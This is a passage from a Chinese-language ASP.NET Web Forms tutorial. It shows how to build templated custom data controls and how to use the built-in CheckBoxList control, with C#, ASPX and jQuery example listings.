`IDataItemContainer` 是数据值的包装器，通过 `DataItem` 属性公开，并定义了表 35-2 中所示的属性。

表 35-2. IDataItemContainer 接口定义的属性

| 名称 | 描述 |
| --- | --- |
| `DataItem` | 返回数据项；当控件实现 `INamingContainer` 接口时，这就是我们通过 `Item` 属性检索的内容。 |
| `DataItemIndex` | 返回数据项在数据方法序列中的位置。 |
| `DisplayIndex` | 返回数据项在控件中显示的位置——这允许存在并非所有数据项都显示，或数据项显示顺序与数据方法序列顺序不同的可能性。 |

数据项在序列中的位置通过 `DataItemIndex` 和 `DisplayIndex` 属性表示。所有三个属性都可以在代码块中引用，我们将在本章后面演示如何使用容器定义的成员。在清单 35-14 中，我们的容器控件类名为 `ElementItem`，定义如下：

```csharp
... public class ElementItem : Control, IDataItemContainer {
    public ElementItem(int index, object dataItem) {
        DataItemIndex = index;
        DataItem = dataItem;
    }
    public object DataItem { get; set; }
    public int DataItemIndex { get; set; }
    public int DisplayIndex {
        get { return DataItemIndex; }
    }
} ...
```

除了实现接口所需的属性外，我们还添加了一个构造函数，允许我们从数据控件传递数据值及其在序列中的位置。

### 实现模板属性

下一步是向数据控件添加一个属性，以便 ASP.NET 在解析 Web Form 中的标记时能够向我们提供模板。以下是我们的属性：

```csharp
... [TemplateContainer(typeof(ElementItem))]
public ITemplate ItemTemplate { get; set; } ...
```

该属性的类型是 `ITemplate` 接口，它定义了表 35-3 中所示的单一方法。

表 35-3. ITemplate 接口定义的属性

| 名称 | 描述 |
| --- | --- |
| `InstantiateIn(container)` | 将模板中包含的标记片段添加到指定的容器控件中（该控件必须实现 `IDataItemContainer` 接口，如上一节所述）。 |

我们将在下一节展示如何使用此方法。属性的名称是我们希望用于定义模板的元素类型。我们指定了 `ItemTemplate`，这是一个常见的约定，稍后当我们将修改后的控件应用于 Web Form 时，你将看到我们如何使用这个名称。定义属性的最后一步是应用 `TemplateContainer` 特性。这告诉 ASP.NET 该属性将用于存储模板，并通过特性参数指定我们将使用的容器控件类的类型——在本例中为 `ElementItem`。

### 应用模板

一旦我们定义了容器控件和模板属性，实际应用模板就非常简单了：

```csharp
... protected override void RenderContents(HtmlTextWriter writer) {
    writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("customSelect"));
    writer.RenderBeginTag(HtmlTextWriterTag.Select);
    for (int i = 0; i < dataArray.Length; i++) {
        ElementItem elem = new ElementItem(i, dataArray[i]);
        ItemTemplate.InstantiateIn(elem);
        elem.DataBind();
        elem.RenderControl(writer);
    }
    writer.RenderEndTag();
} ...
```

对于每个数据项，我们创建一个 `ElementItem` 类的实例，并传入数据项的位置和数据项本身。
```


（在此数据控件中我们不使用位置属性，但需要从 `IDataContainer` 属性返回一个值——本章稍后部分，我们将展示一个更复杂的示例，该示例确实依赖于容器属性。）

创建 `ElementItem` 对象后，我们将其作为参数传递给 `ItemTemplate` 属性返回的 `ITemplate` 实现对象的 `InstantiateIn` 方法。我们无需自行解析模板和设置属性——ASP.NET 会为我们处理这些。下一步是在容器控件上调用 `DataBind` 方法——这会解析模板片段中包含的代码块的值，并为最后一步做好准备，即通过调用 `RenderControl` 方法将容器控件的内容写入 `HtmlTextWriter` 对象。

### 将模板应用于控件

现在我们可以重新定义在 `Default.aspx` Web 窗体中应用 `DataSelect` 控件以使用模板的方式。首先，我们更新了 Web 窗体代码隐藏文件，使 `GetCategories` 方法返回更复杂的数据类型，如清单 35-15 所示。

***清单 35-15***。更新 Default.aspx.cs 代码隐藏文件

```
using System.Collections.Generic;
using System.Linq;
using System.Web.ModelBinding;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class Default : System.Web.UI.Page {
        public IEnumerable<Product> GetProductData(
                [Control("dSelect", "Value")] string filterSelect) {
            var productData = new Repository().Products;
            return (filterSelect ?? "All") == "All" ? productData
                : productData.Where(p => p.Category == filterSelect);
        }

        public IEnumerable<Product> GetCategories() {
            return new Product[] {new Product { Category = "All" }}
                .Concat((new Repository().Products
                .GroupBy(p => p.Category).Select(g => g.First())
                .OrderBy(c => c.Category)));
        }
    }
}
```

我们希望 `GetCategories` 数据方法返回一个复杂类型，以便演示我们的模板，因此我们使用 LINQ 生成一个 `Product` 对象序列，其中每个类别对应一个 `Product`，外加一个仅用于传达特殊类别 `All` 的 `Product` 对象。在清单 35-16 中，您可以看到我们如何更改 `Default.aspx` Web 窗体中 `DataSelect` 控件的声明，以便使用模板。

***清单 35-16***。在 Default.aspx 文件中使用模板与 DataSelect 控件

```
...
<div>筛选条件：
    <CC:DataSelect id="dSelect" ItemType="Data.Models.Product"
            SelectMethod="GetCategories" runat="server" >
        <ItemTemplate>
            <option><%# Item.Category %></option>
        </ItemTemplate>
    </CC:DataSelect>
    <button type="submit">提交</button>
</div>
...
```

我们将 `ItemType` 设置为 `Product` 模型类，并添加了一个子 `ItemTemplate` 元素。`ItemTemplate` 包含一段 HTML 片段，该片段将为数据方法生成的每个项生成，并作为子元素放置在 `select` 元素中。当然，`select` 元素内只允许使用 `option` 元素，这限制了 HTML 片段的性质，但模板可以包含任何所需的标记。在我们的示例中，该片段包含一个数据绑定代码块，它使用 `Item` 关键字引用 `Category` 属性，并将其作为 `option` 元素的内容插入。

生成的强类型数据控件支持为每个数据项实例化的模板，您可以通过启动应用程序并请求 `Default.aspx` 文件来查看效果，如图 35-4 所示。

![9781430242543_Fig35-04.jpg](img/9781430242543_Fig35-04.jpg)

图 35-4。创建自定义数据控件

### 为模板添加功能

如果您尝试使用该控件，会发现我们又回到了起点；`DataSelect` 控件生成的 `select` 元素在选择一个值后会重置为 `All` 值。

我们可以使用本章前面 `Repeater` 控件所需的同类技术来解决这个问题，但我们将采用更优雅的方法，让 `DataSelect` 控件为模板标记提供一些额外信息，这些信息可用于设置 `option` 元素上的 `selected` 属性。您可以在清单 35-17 中看到我们对 `Controls/DataSelect.cs` 文件所做的更改。

***清单 35-17***。在 Controls/DataSelect.cs 文件中为模板标记提供额外服务

```
using System.Collections;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Data.Controls {
    public class DataSelect : DataBoundControl, INamingContainer  {
        private object[] dataArray;

        public DataSelect() {
            Load += (src, args) => {
                dataArray = ViewState["data"] as object[];
                if (dataArray == null) {
                        DataBind();
                }
            };
        }

        public string Value {
            get { return Context.Request.Form[GetId("customSelect")]; }
        }
        
        [TemplateContainer(typeof(ElementItem))]
        public ITemplate ItemTemplate { get; set; }

        protected override void PerformDataBinding(IEnumerable data) {
            ViewState["data"] = dataArray = data.Cast<object>().ToArray();
        }

        protected override void RenderContents(HtmlTextWriter writer) {
            writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("customSelect"));
            writer.RenderBeginTag(HtmlTextWriterTag.Select);
            for (int i = 0; i < dataArray.Length; i++) {
                ElementItem elem = new ElementItem(i, dataArray[i]);
                elem.SelectedValue = Value;
                ItemTemplate.InstantiateIn(elem);
                elem.DataBind();
                elem.RenderControl(writer);
            }
            writer.RenderEndTag();
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }

    public class ElementItem : Control, IDataItemContainer {
        public ElementItem(int index, object dataItem) {
            DataItemIndex = index;
            DataItem = dataItem;
        }
        public object DataItem { get; set;}
        public int DataItemIndex { get; set;}
        public int DisplayIndex {
            get { return DataItemIndex; }
        }

        public string SelectedValue { get; set; }
        public string GenerateSelect(string category) {
            return category == SelectedValue ? "selected" : null;
        }
    }
}
```

我们向 `ElementItem` 类添加了一个属性和一个方法，这些将可供模板中的数据绑定代码块访问。我们将 `SelectedValue` 属性设置为与 `DataSelect` 控件定义的 `Value` 属性匹配，并且如果作为参数指定的类别与 `SelectedValue` 属性匹配，`GetSelect` 方法将生成一个 `selected` 属性。您可以在清单 35-18 中看到我们如何利用这些新增功能，该清单显示了 `Default.aspx` Web 窗体中 `DataSelect` 控件的声明。

***清单 35-18***。在 Default.aspx 文件中访问容器功能

```
...
<div>筛选条件：
    <CC:DataSelect id="dSelect" ItemType="Data.Models.
```



```asp
<CC:DataSelect id="dSelect" ItemType="Data.Models.Product" SelectMethod="GetCategories" runat="server">
    <ItemTemplate>
        <option <%# Container.GenerateSelect(Item.Category) %>>
            <%# Item.Category %>
        </option>
    </ItemTemplate>
</CC:DataSelect>
<button type="submit">Submit</button>
```

除了使用 `Item` 关键字引用数据项外，我们还可以使用 `Container` 来引用模板实例化所在的 `Control`；在本例中，它是 `ElementItem` 类的一个实例。我们利用这一特性调用 `GenerateSelect` 方法，并将 `Item.Category` 属性的值作为参数传入——请注意，我们可以自由混合引用 `Container` 和 `Item`。这样做的结果是，如果选项的分类与表单值（该值通过 `DataSelect` 控件传递给 `ElementItem` 对象）匹配，我们生成的 `option` 元素将包含一个 `selected` 属性。如果不匹配，则生成 `null` 值，而 ASP.NET 足够智能，不会在响应中渲染 `null` 值。你可以在图 35-5 中看到这种状态效果，该图展示了我们如何通过在容器控件中提供额外的属性和方法来增强模板的功能。

![9781430242543_Fig35-05.jpg](img/9781430242543_Fig35-05.jpg)

图 35-5. 使用容器控件功能创建有状态的 select 元素

### 综合运用

为了完成本章，我们将创建一个自定义数据控件，用于生成 `Default.aspx` 文件中的表格元素，以替代 `Repeater` 和文本元素的组合。这次我们将逆向操作，从控件声明开始，你可以在清单 35-19 中看到该声明。

**清单 35-19.** 在 `Default.aspx` 文件中声明一个新的自定义控件

```asp
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Data.Default" %>

<%@ Register TagPrefix="CC" Assembly="Data" Namespace="Data.Controls" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
        th, td { text-align: left;}
        td {padding-bottom: 5px;}
        th, table { border-bottom: solid thin black;}
        th:last-child, td:last-child { text-align: right;}
        body { font-family: "Arial Narrow", sans-serif;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <CC:DataTable ItemType="Data.Models.Product" SelectMethod="GetProductData"
                    runat="server">
                <HeaderTemplate>
                    <tr><th>名称</th><th>分类</th><th>价格</th></tr>
                </HeaderTemplate>
                <RowTemplate>
                    <tr>
                        <td><%#: Item.Name %></td>
                        <td><%#: Item.Category %></td>
                        <td><%#: Item.Price.ToString("F2") %></td>
                    </tr>
                </RowTemplate>
            </CC:DataTable>
        </div>
        <div>筛选：
            <CC:DataSelect id="dSelect" ItemType="Data.Models.Product"
                    SelectMethod="GetCategories" runat="server" >
                <ItemTemplate>
                    <option <%# Container.GenerateSelect(Item.Category) %>>
                        <%# Item.Category %>
                    </option>
                </ItemTemplate>
            </CC:DataSelect>
            <button type="submit">提交</button>
        </div>
    </form>
</body>
</html>
```

我们声明了一个名为 `DataTable` 的控件，设置了 `ItemType` 属性，使该控件能够与 `Product` 模型配合使用，并设置了 `SelectMethod` 属性，以便从 Web Form 代码隐藏类的方法中获取数据值。

（请注意，`GetProductData` 与我们之前用于提供 `Repeater` 控件的数据方法是相同的。）

![image](img/sq.jpg) **提示** 我们不需要注册此控件——在 `Controls` 文件夹的 Web Form 中已经存在一个用于服务器控件的 `Register` 指令。我们将在第 31 章中解释控件注册的工作原理。

我们定义了两个模板，一个用于生成表格的标题部分，另一个将为每个数据项实例化以创建表格行。为了创建该控件，我们在 `Controls` 文件夹中添加了一个名为 `DataTable.cs` 的类文件，并定义了清单 35-20 中所示的代码。

**清单 35-20.** `Controls/DataTable.cs` 文件的内容

```csharp
using System.Collections;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Data.Controls {
    public class DataTable : DataBoundControl, INamingContainer {
        private object[] dataArray;

        public DataTable() {
            Load += (src, args) => {
                dataArray = ViewState["data"] as object[];
                if (dataArray == null) {
                        DataBind();
                }
            };
        }

        [TemplateContainer(typeof(TableItem))]
        public ITemplate HeaderTemplate { get; set; }

        [TemplateContainer(typeof(TableItem))]
        public ITemplate RowTemplate { get; set; }

        protected override void PerformDataBinding(IEnumerable data) {
            ViewState["data"] = dataArray = data.Cast<object>().ToArray();
        }

        protected override void RenderContents(HtmlTextWriter writer) {
            writer.RenderBeginTag(HtmlTextWriterTag.Table);

            writer.RenderBeginTag(HtmlTextWriterTag.Thead);
            TableItem item = new TableItem(-1, null);
            HeaderTemplate.InstantiateIn(item);
            item.DataBind();
            item.RenderControl(writer);
            writer.RenderEndTag();

            for (int i = 0; i < dataArray.Length; i++) {
                item = new TableItem(i, dataArray[i]);
                RowTemplate.InstantiateIn(item);
                item.DataBind();
                item.RenderControl(writer);
            }
            writer.RenderEndTag();
        }
    }

    public class TableItem : Control, IDataItemContainer {
        public TableItem(int index, object dataItem) {
            DataItem = dataItem;
            DataItemIndex = index;
        }
        public object DataItem { get; set; }
        public int DataItemIndex { get; set; }
        public int DisplayIndex { get { return DataItemIndex; }}
    }
}
```

一旦你了解了数据控件的结构，就会发现有一个基本模式可以遵循。我们将数据存储在视图状态中。我们创建一个容器控件（本例中称为 `TableItem`），用作模板实例的容器。我们实例化模板——`HeaderTemplate` 实例化一次，`RowTemplate` 为每个数据项实例化一次，以生成表格内容。在本例中，我们无需处理表单值，因为我们只是生成数据，但在其他所有方面，你可以看到这个数据控件与我们本章前面创建的 `DataSelect` 控件类似。我们的 `DataTable` 控件生成的 HTML 在视觉上没有差异，但你可以在图 35-6 中看到它生成的响应。

![9781430242543_Fig35-06.jpg](img/9781430242543_Fig35-06.jpg)

图 35-6. 使用自定义数据控件生成表格元素

### 总结

在本章中，我们探讨了 ASP.NET 对数据绑定的支持，即向控件引入数据的过程。我们解释了数据方法是如何定义的，如何使用强类型控件，以及如何支持 `Item` 和 `Container` 等关键字。




我们展示了如何应用这些概念来创建自定义数据控件——这出奇地简单，并且能让您在应用程序中获得所需的确切行为。在下一章中，我们将展示内置数据控件如何利用数据绑定和模型绑定功能来提供对应用程序中数据的访问。

## 第 36 章 基本数据控件

![image](img/frontdot.jpg)

在本章中，我们将展示 ASP.NET 提供的第一组内置控件，它们利用了第 34 章和第 35 章中描述的模型绑定和数据绑定功能。我们将逐一介绍每个控件，展示它们的工作原理，并解释各自的优缺点。

数据控件分为两个不同的类别——*基本*控件和*复杂*控件。我们在本章中介绍基本控件，并在第 37 章中介绍复杂控件。所有数据控件都遵循相似的设计模式，因此我们将深入描述每个类别中的第一个控件，以便您理解底层机制，然后更简要地描述其他控件，并突出它们的共同点。

### 选择数据控件

在项目中知道使用哪个数据控件可能会令人困惑，因此在表 36-1 中，我们列出了数据控件最常应用的问题或任务，以及每个问题或任务对应的数据控件解决方案。

**表 36-1. 常见问题及其解决方案的数据控件**

| 问题 | 解决方案 |
| --- | --- |
| 为序列中的每个数据对象创建一组`input`元素。 | 如果您希望用户能够选择多个数据值，请使用`CheckBoxList`；如果您希望限制用户只能选择一个值，请使用`RadioButtonList`控件。 |
| 创建一个`select`元素，并用数据对象中的值填充它。 | 如果您希望用户能够选择多个数据值，请使用`DropDownList`；如果您希望限制用户只能选择一个值，请使用`ListBox`控件。 |
| 创建一个`ol`或`ul`元素，并用从数据对象创建的`li`元素填充它。 | 使用`BulletedList`控件。 |
| 以表格/网格格式显示一系列数据对象。 | 如果您想创建只读显示，请使用`Repeater`控件；如果您希望用户能够编辑、创建和删除数据项，请使用`ListView`控件。`ListView`控件在第 37 章中描述。 |
| 以表格/网格格式显示单个数据对象。 | 使用`FormView`控件，该控件在第 37 章中描述。 |
| 使用模板创建自定义数据布局。 | 使用`Repeater`控件创建只读显示；使用`ListView`控件允许用户创建、编辑和删除数据；使用`FormView`显示或编辑单个数据对象。 |

正如我们将要演示的，创建自定义数据控件相当简单，并且可以用来规避内置控件的一些限制。我们将在本章末尾演示如何创建自定义数据控件。

ASP.NET 框架包含一些我们未描述的控件。我们省略这些控件，要么是因为它们已被我们描述的控件所取代，要么是因为这些控件迫使程序员采用我们不推荐的工作方式。在表 36-2 中，您可以看到我们避免使用的控件以及您应该使用的替代控件。

**表 36-2. 不应使用的数据控件**

| 名称 | 改用 | 原因 |
| --- | --- | --- |
| `DetailsView` | `FormView` | `FormView`控件提供了对模板的广泛支持，这使我们能够直接处理生成的 HTML 元素并自定义数据布局。 |
| `DataList` | `ListView` | `ListView`控件取代了`DataList`控件。 |
| `GridView` | `Repeater`或`ListView` | `GridView`控件灵活性较差，并且某些功能需要使用专门的内置控件。 |
| `DataGrid` | `Repeater`或`ListView` | `DataGrid`控件灵活性较差，并且某些功能需要使用专门的内置控件。 |

### 准备示例项目

本章我们将继续使用在第 35 章中创建的`Data`项目。在本章中，我们将创建多个使用相同 CSS 样式的 Web 窗体。为了避免在每个 Web 窗体中重复样式，我们创建了一个名为`Styles.css`的样式表，其内容见清单 36-1。

***清单 36-1***. `Styles.css`文件的内容

```css
body { font-family: "Arial Narrow", sans-serif;}
div { margin-bottom: 10px; }
th, td { text-align: left; }
td { padding-bottom: 5px; }
th, table { border-bottom: solid thin black; }
th:last-child, td:last-child { text-align: right; }
tr.alternate { background-color: lightgray; }
```

### 添加 jQuery

本章我们将使用 jQuery 来演示如何处理某些数据控件生成的 HTML 元素。要将 jQuery 添加到项目中，请从 Visual Studio 的“项目”菜单中选择“管理 NuGet 程序包”，在“联机”部分找到 jQuery，然后单击“安装”按钮下载并安装该程序包。（第 4 章提供了更详细的说明。）该程序包将在项目中创建一个`Scripts`文件夹，其中包含 jQuery 文件。我们目前不需要对 jQuery 做任何操作——我们将在本章后面使用它。

### 使用列表数据控件

ASP.NET 包含一组基本数据控件，可用于生成常见的 HTML 元素。我们在第 35 章中使用了其中一个控件`DropDownList`，在本章中，我们将详细重新审视该控件以及类似的内置控件。在表 36-3 中，我们总结了基本数据控件及其生成的 HTML 元素。

**表 36-3. 基本数据控件及其生成的 HTML 元素**

| 控件 | 描述 |
| --- | --- |
| `CheckBoxList` | 生成一组`type`属性设置为`checkbox`的`input`元素。当您希望允许用户选择多个值时使用此控件。每个`input`元素都附带一个描述性的`label`元素；这些元素可以以表格单元格或列表项的形式布局。 |
| `DropDownList` | 生成一个`select`元素，其中包含每个数据对象对应的`option`元素。`select`元素配置为显示下拉列表。 |
| `ListBox` | 生成一个`select`元素，该元素同时显示多个值并允许选择多个值。 |
| `RadioButtonList` | 与`CheckBoxList`控件类似，不同之处在于`input`元素的`type`属性设置为`radio`，允许选择单个值。 |
| `BulletedList` | 创建一个`ol`或`ul`元素，其中包含每个数据对象对应的`li`元素。 |

这些控件都派生自`ListControl`类，并共享共同的特性和特征——其中最重要的是它们以列表形式显示一系列数据项。用于显示列表的 HTML 元素因控件而异，但基本前提是相同的，正如我们稍后开始展示示例时所演示的那样。在表 36-4 中，我们列出了`ListControl`类定义的最有用的成员。

**表 36-4. `ListControl`类定义的成员**

| 名称 | 描述 |
| --- | --- |
| `ClearSelection()` | 重置控件，使没有项目被选中。 |




| | `AppendDataBoundItems` | 若设为 `true`，则数据方法中的项会追加到声明式定义的项之后。默认值 `false` 会导致数据方法中的项替换所有声明式项。 |
| | `Items` | 返回一个 `ListItem` 对象集合，表示由派生控件管理的数据。 |
| | `SelectedIndex` | 返回所选数据项的索引。 |
| | `SelectedItem` | 返回一个 `ListItem`，表示所选数据项。 |
| | `SelectedValue` | 返回所选数据项的值属性/特性。 |

`ListControl` 类内部依赖 `ListItem` 类来表示数据项，稍后我们将详细描述这个类。

### 使用 CheckBoxList 控件

`CheckBoxList` 控件会生成一组 `input` 元素（其 `type` 属性设为 `checkbox`），以及一些辅助的 `label` 元素（用于描述 `input` 元素）和一些用于控制布局的结构元素。为了演示该控件的使用，我们创建了一个名为 `Check.aspx` 的 Web 表单，如清单 36-2 所示。

***清单 36-2***。`Check.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Check.aspx.cs" Inherits="Data.Check" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px; } </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <asp:CheckBoxList ID="cbl" AppendDataBoundItems="true"
                    SelectMethod="GetProducts" runat="server">
                <asp:ListItem Text="All" Selected="True" />
            </asp:CheckBoxList>
        </div>
        <div>
            Selection: <span id="selection" runat="server"></span>
        </div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

这里我们应用了内置的 `CheckBoxList` 控件，并指定获取数据的数据方法名为 `GetProducts`。我们还将 `AppendDataBoundItems` 属性设为 `true`——这是从 `ListControl` 类继承的属性/特性之一，意味着我们可以将数据方法中的项与声明式定义的项混合使用。我们使用 `ListItem` 控件来创建声明式项，所用属性如表 36-5 所述。

表 36-5。`ListItem` 控件定义的属性

| 名称 | 描述 |
| --- | --- |
| `Enabled` | 指定由 `ListItem` 生成的 HTML 元素上 `enabled` 属性的值。默认值为 `true`。 |
| `Selected` | 指定由 `ListItem` 生成的 HTML 元素是否包含 `selected` 属性。默认值为 `false`。 |
| `Text` | 指定由 `ListItem` 生成的 HTML 元素将显示的文本。`CheckBoxList` 控件通过 `Label` 元素显示此文本。 |
| `Value` | 指定由 `ListItem` 生成的 HTML 元素的 `value` 属性。 |

我们在 Web 表单中声明的 `ListItem` 的 `Text` 值为 `All`，如果没有显式赋值，`CheckBoxList` 控件也会将此值应用于 `Value` 属性。在清单 36-3 中，你可以看到我们如何为 `Check.aspx` Web 表单实现代码隐藏类。

***清单 36-3***。`Check.aspx.cs` 代码隐藏文件的内容

```
using System;
using System.Collections.Generic;
using System.Linq;
using System.Web.UI.WebControls;
using Data.Models.Repository;

namespace Data {
    public partial class Check : System.Web.UI.Page {

        public IEnumerable<string> GetProducts() {
            return new Repository().Products.Select(p => p.Name);
        }
    }
}
```

请注意，在 `Check.aspx` Web 表单中声明 `CheckBoxList` 控件时，我们并未应用 `ItemType` 属性。即使数据项是使用 `ListItem` 对象声明式创建的，数据方法提供的任何对象都会通过调用 `ToString` 方法转换为 `string` 值，这与 `ItemType` 属性的设置无关。这可能会使 `CheckBoxList` 控件的使用变得困难，因为我们无法控制数据方法生成的 `string` 值如何转换为 `ListItem` 对象。我们无法使用数据项来指定哪些数据项应被选中或启用，也无法为 `value` 属性以及 `CheckBoxList` 控件在每个 `input` 元素旁边生成的 `Label` 元素的内容提供不同的值。

### 控制元素布局

启动应用程序并请求 `Check.aspx` Web 表单，即可看到 `CheckBoxList` 控件的效果，如图 36-1 所示。

![9781430242543_Fig36-01.jpg](img/9781430242543_Fig36-01.jpg)

图 36-1。使用 `CheckBoxList` 控件显示数据值

`CheckBoxList` 控件不仅生成 `input` 元素。它还会生成描述数据项的 `label` 元素以及一些提供布局的结构元素。通过查看发送到浏览器的 HTML，你可以看到 `CheckBoxList` 控件生成的完整元素集，类似于以下内容：

```
...
<table id="cbl">
  <tr>
    <td>
      <input id="cbl_0" type="checkbox" name="cbl$0" checked="checked" value="All" />
      <label for="cbl_0">All</label>
    </td>
  </tr>
  <tr>
    <td>
      <input id="cbl_1" type="checkbox" name="cbl$1" value="Kayak" />
      <label for="cbl_1">Kayak</label>
    </td>
  </tr>
  <!-- 为简洁起见，省略了其他表格行 -->
</table>
...
```

默认情况下，`CheckBoxList` 控件会创建一个 `table` 元素，每个数据项对应一行，由一个 `label` 元素和一个 `type` 属性为 `checkbox` 的 `input` 元素表示。`CheckBoxList` 控件可以使用表 36-6 中描述的属性配置为使用不同的布局。

表 36-6。`CheckBoxList` 控件定义的布局属性

| 名称 | 描述 |
| --- | --- |
| `RepeatColumns` | 指定用于显示元素的表格列数。默认将所有数据项显示在单列中，但设置此属性会创建一个网格。 |
| `RepeatDirection` | 指定数据项在表格中的排列方向。支持的值有 `Vertical`（默认值）和 `Horizontal`。 |
| `RepeatLayout` | 指定用于支持 `label` 和 `input` 元素的结构元素。支持的值有 `Table`（默认值；元素在 `table` 元素中以行和列布局）、`Flow`（元素由 `br` 元素分隔）、`UnorderedList`（数据项是 `ul` 元素中的 `li` 元素）和 `OrderedList`（数据项是 `ol` 元素中的 `li` 元素）。 |

我们认为 `RepeatLayout` 属性的 `Table` 值是唯一有用的，因为当与 `RepeatColumns` 属性结合使用时，它可以创建一个简单的网格。在图 36-2 中，你可以看到将 `RepeatColumns` 属性设为 `3` 的效果，这会创建一个包含三列数据项的表格，如清单 36-4 所示。

***清单 36-4***。在 `Check.aspx` 文件中为控件生成的布局添加额外列

```
...
```



```html
<div>
    <asp:CheckBoxList ID="cbl" AppendDataBoundItems="true" RepeatColumns="3"
        SelectMethod="GetProducts" runat="server">
        <asp:ListItem Text="All" Selected="True" />
    </asp:CheckBoxList>
</div>
```

![9781430242543_Fig36-02.jpg](img/9781430242543_Fig36-02.jpg)

图 36-2. 在网格中显示数据项

### 处理选择操作

判断用户选中了哪些复选框有点特殊。`SelectedIndex`、`SelectedItem` 和 `SelectedValue` 属性都只返回用户选中的第一个复选框的详细信息，但这并不是特别有用，因为呈现复选框列表的吸引力在于允许多选。相反，我们需要处理由 `Items` 属性返回的 `ListItem` 对象集合，并检查每个对象的 `Selected` 属性。你可以在清单 36-5 中看到我们是如何做到这一点的，该清单展示了代码隐藏文件中的新增内容。

**清单 36-5.**  在 Check.aspx.cs 文件中处理选择操作

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Web.UI.WebControls;
using Data.Models.Repository;

namespace Data {
    public partial class Check : System.Web.UI.Page {

        protected void Page_Load(object src, EventArgs args) {
            if (IsPostBack) {
                List<string> selected = new List<string>();
                foreach (ListItem item in cbl.Items) {
                    if (item.Selected) {
                        selected.Add(item.Value);
                    }
                }
                selection.InnerText = String.Join(", ", selected.ToArray());
            }
        }

        public IEnumerable<string> GetProducts() {
            return new Repository().Products.Select(p => p.Name);
        }
    }
}
```

我们通过枚举 `CheckBoxList.Items` 属性返回的 `ListItems` 来处理 `Load` 事件，并构建一个包含已选中值的集合。我们使用 `String.Join` 方法将这些值合并成一个字符串，然后用它来设置 Web Form 中定义的服务器端 `span` 元素的 `InnerText` 属性。你可以通过启动应用程序、请求 `Check.aspx` Web Form、选择几个值并单击“提交”按钮来查看结果，如图 36-3 所示。

![9781430242543_Fig36-03.jpg](img/9781430242543_Fig36-03.jpg)

图 36-3. 使用 CheckBoxList 控件处理多选

### 处理控件事件

`CheckBoxList` 控件定义了我们在表 36-7 中描述的事件。我们将在第 38 章中介绍丰富的 UI 控件时解释控件如何支持事件。

表 36-7. CheckBoxList 控件支持的事件

| 名称 | 描述 |
| --- | --- |
| `SelectedIndexChanged` | 当用户选择发生变化时触发。 |
| `TextChanged` | 当 `Text` 和 `SelectedValue` 属性发生变化时触发。 |

这些事件本质上是等效的，你可以处理其中任何一个，以便在用户做出选择时得到通知，如清单 36-6 所示。

**清单 36-6.**  通过 Check.aspx.cs 文件中的控件处理事件来处理选择

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Web.UI.WebControls;
using Data.Models.Repository;

namespace Data {
    public partial class Check : System.Web.UI.Page {

        protected void Page_Init(object src, EventArgs args) {
            cbl.SelectedIndexChanged += (s, a) => {
                List<string> selected = new List<string>();
                foreach (ListItem item in cbl.Items) {
                    if (item.Selected) {
                        selected.Add(item.Value);
                    }
                }
                selection.InnerText = String.Join(", ", selected.ToArray());
            };
        }

        public IEnumerable<string> GetProducts() {
            return new Repository().Products.Select(p => p.Name);
        }
    }
}
```

到现在你大概已经意识到，我们并不喜欢这类事件——我们将在第 38 章中再次探讨这个主题。我们强烈倾向于更直接地处理 Web Form 中的控件，并建议你也这样做，遵循我们在清单 36-5 中演示的方法。

![image](img/sq.jpg) **注意**  所有列表数据控件都支持这些事件。我们不打算演示其他列表控件的事件用法，因为那样会显得重复——而且我们更倾向于在响应我们在第 16 章中描述的标准 `Page`/`Control` 生命周期事件时处理控件。

### 在客户端脚本中处理生成的元素

数据控件使用一种可预测的算法来设置它们生成的 HTML 元素的 `id` 属性：数据控件的 `ClientID` 值与下划线（`_` 字符）以及数据项在数据方法生成的序列中的位置（从 `0` 开始）连接而成。如果你将 `AppendDataBoundItems` 属性设置为 `true`，那么你声明的 `ListItem` 控件将首先被编号，然后是数据方法返回的项。

在 `Check.aspx` Web Form 中，我们将 `CheckBoxList` 控件的 `id` 设置为 `cbl`，这意味着第一个输入元素的 `id` 将是 `cbl_0`，第二个将是 `cbl_1`，依此类推。这使得编写客户端 JavaScript 代码来操作数据控件生成的元素变得很容易，如清单 36-7 所示。

**清单 36-7.**  向 Check.aspx 文件添加客户端代码

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Check.aspx.cs" Inherits="Data.Check" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
    <script src="Scripts/jquery-1.8.2.js"></script>
    <script>
        var IDs = {
            controlSelector: "#<%= cbl.ClientID %> input",
            allInputID: "<%= cbl.ClientID %>_0",
            allInputSelector: "#<%= cbl.ClientID %>_0"
        }
        $(document).ready(function () {
            $(IDs.controlSelector).change(function (e) {
                var selection = (e.target.id == IDs.allInputID) ?
                    $(IDs.controlSelector).not(IDs.allInputSelector)
                         .attr("checked", false) :
                    $(IDs.allInputSelector).attr("checked", false);
                selection.attr("checked", false);
            });
        });
    </script>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <asp:CheckBoxList ID="cbl" AppendDataBoundItems="true" RepeatColumns="3"
                    SelectMethod="GetProducts" runat="server">
                <asp:ListItem Text="All" Selected="True" />
            </asp:CheckBoxList>
        </div>
        <div>
            Selection: <span id="selection" runat="server"></span>
        </div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

